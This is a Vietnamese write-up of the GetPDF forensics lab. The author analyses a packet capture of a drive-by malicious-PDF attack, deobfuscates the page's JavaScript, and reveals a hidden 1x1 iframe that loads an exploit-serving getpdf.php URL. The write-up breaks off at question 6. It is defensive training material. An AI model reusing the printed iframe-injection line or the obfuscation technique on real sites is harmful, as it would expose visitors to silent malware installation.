# GetPDF Lab

## 1. Bối cảnh 

PDF là định dạng tài liệu được dùng phổ biến nhất để trao đổi thông tin trực tuyến. Chính sự phổ biến này khiến tội phạm mạng lợi dụng nó để phát tán mã độc đến người dùng thiếu cảnh giác. Khả năng tạo file PDF độc hại để phát tán mã độc đã được tích hợp trong nhiều exploit kit, và vì người dùng thường ít đề phòng khi mở PDF nên đây trở thành một vector tấn công hiệu quả.

Bài Lab cung cấp file bắt gói lala.pcap chứa lưu lượng mạng của một cuộc tấn công PDF độc hại điển hình: một người dùng mở trang web đã bị chiếm quyền, trang này chuyển hướng trình duyệt tới URL của một file PDF độc hại. Khi plug-in PDF của trình duyệt mở file, phiên bản Adobe Acrobat Reader chưa được vá bị khai thác, từ đó mã độc được tải xuống và cài đặt âm thầm lên máy người dùng.

Nhiệm vụ của mình là đóng vai chuyên viên SOC: phân tích lưu lượng mạng và file PDF độc hại để dựng lại diễn biến cuộc tấn công, xác định các IOCs cùng cách khai thác, từ đó trả lời các câu hỏi của bài.

## 2. Điều tra 

### Q1: How many URL path(s) are involved in this incident?

- Đầu tiên mình sẽ liệt kê toàn bộ các gói tin yêu cầu HTTP (`http.request`) trong tệp `lala.pcap` bằng `tshark`: `tshark -r lala.pcap -Y "http.request" -T fields -e frame.number -e http.request.method -e http.request.uri`

<img width="1050" height="187" alt="image" src="https://github.com/user-attachments/assets/3965bf5c-e6ba-4e39-b53b-d03a06ff4418" />

- Kết quả ghi nhận tổng cộng 7 yêu cầu HTTP `GET`
- Sau đó mình thực hiện loại bỏ đường dẫn trùng lặp để đếm số lượng đường dẫn duy nhất: `tshark -r lala.pcap -Y "http.request" -T fields -e http.request.uri | sort -u | nl`

<img width="800" height="167" alt="image" src="https://github.com/user-attachments/assets/fd94da71-9d01-42ec-849c-01786ce9c39a" />

- Kết quả cho thấy tổng cộng có `6` đường dẫn URL riêng biệt liên quan đến sự cố này.

### Q2: What is the URL which contains the JS code?

- Mình mở tệp `lala.pcap` bằng Wireshark và nhập bộ lọc hiển thị `http` để quan sát toàn bộ luồng giao tiếp web.

<img width="1917" height="988" alt="image" src="https://github.com/user-attachments/assets/9ee21427-a89c-405f-a40f-57208bb5cf94" />

- Mình chọn gói tin số `9` (`GET /forensic_challenge/ HTTP/1.1`) sau đó xem HTTP Stream** (`tcp.stream eq 0`).

<img width="1917" height="1015" alt="image" src="https://github.com/user-attachments/assets/e62df2ab-5141-403d-9971-41d97881c989" />

- Quan sát chuỗi chuyển hướng và phản hồi trên cùng phiên kết nối HTTP/1.1 (`Connection: keep-alive`) mình thấy được

  -  Yêu cầu ban đầu tại gói tin số `6` (`GET /forensic_challenge`) nhận mã phản hồi `301 Moved Permanently` (gói số `8`) với header `Location: http://blog.honeynet.org.my/forensic_challenge/`.
  -  Yêu cầu tiếp theo tại gói tin số `9` truy cập đúng đường dẫn có dấu gạch chéo cuối: `GET /forensic_challenge/ HTTP/1.1, Host: blog.honeynet.org.my` 

### Q3: What is the URL hidden in the JS code?

- Trong cửa sổ Follow HTTP Stream ở Q2 mình tiếp tục mở phần phản hồi `HTTP/1.1 200 OK` (`Content-Type: text/html`) ứng với yêu cầu `GET /forensic_challenge/` từ `http://blog.honeynet.org.my/forensic_challenge/`.
Copy phần mã JavaScript bị làm rối nằm giữa cặp thẻ `<script>...</script>`.

<img width="1887" height="576" alt="image" src="https://github.com/user-attachments/assets/bafea78f-2902-44e1-a5c7-1d14561c2875" />

- Mã độc chèn biến rác (`XayeZebah`, `ZavevTa`, `XadHef`, `GebJep`, `MaqTa`) và tính toán các tham số (`DexeTelae = 1`, `KesXanavn = 16`, `BeZao = 0`, `FeceSabejo = 2`) nhằm che giấu logic thật. Sau đó dùng `.replace()` kết hợp biểu thức chính quy để khôi phục hai hàm `eval` (gán qua biến `GaDemee`) và `fromCharCode` (gán qua biến `SeWajec`).

- Tách chuỗi văn bản dài thành mảng từ (`DayahDet`); vòng lặp duyệt từng cặp 2 từ liền kề, lấy `(độ dài từ - 1)` đổi sang hệ cơ số 16 (`KesXanavn = 16`) ghép thành mã ASCII cho từng ký tự, lưu vào biến `ZeJexn` rồi thực thi qua `eval`.
- Mình tiến hành dùng Developer Tools (`F12`) → Console, đổi lời gọi thực thi cuối (`GaDemee(ZeJexn);`) thành `console.log(ZeJexn);` để in chuỗi gốc mà không chèn khung ẩn hay tải tệp.

<img width="1567" height="427" alt="image" src="https://github.com/user-attachments/assets/036bcb35-7419-41c4-8c5e-ff2dd6d8ede8" />

- Kết quả in ra là câu lệnh chèn khung `<iframe>` ẩn kích thước `1x1`: `document.write('<iframe scrolling="no" width="1" height="1" border="0" frameborder="0" src="[http://blog.honeynet.org.my/forensic_challenge/getpdf.php](http://blog.honeynet.org.my/forensic_challenge/getpdf.php)"></iframe>')`.

### Q4: What is the MD5 hash of the PDF file contained in the packet?

- Mình tiến hành trích xuất file `fcexploit.pdf` ra ngoài và tính mã băm MD5 của tệp thì thu được kết quả là `659cf4c6baa87b082227540047538c2a`


### Q5: How many object(s) are contained inside the PDF file?

- Sau khi trích xuất tệp `fcexploit.pdf` mình tiến hành kiểm tra số lượng đối tượng (`obj`) bên trong tệp bằng lệnh `grep`: `grep -c -E "^[0-9]+ [0-9]+ obj" fcexploit.pdf`

<img width="511" height="75" alt="image" src="https://github.com/user-attachments/assets/104850b5-cf34-4d41-9b7b-dd4cbecb41ca" />


- Kết quả đếm được trong tệp là `19`.

### Q6: How many filtering schemes are used for the object streams?

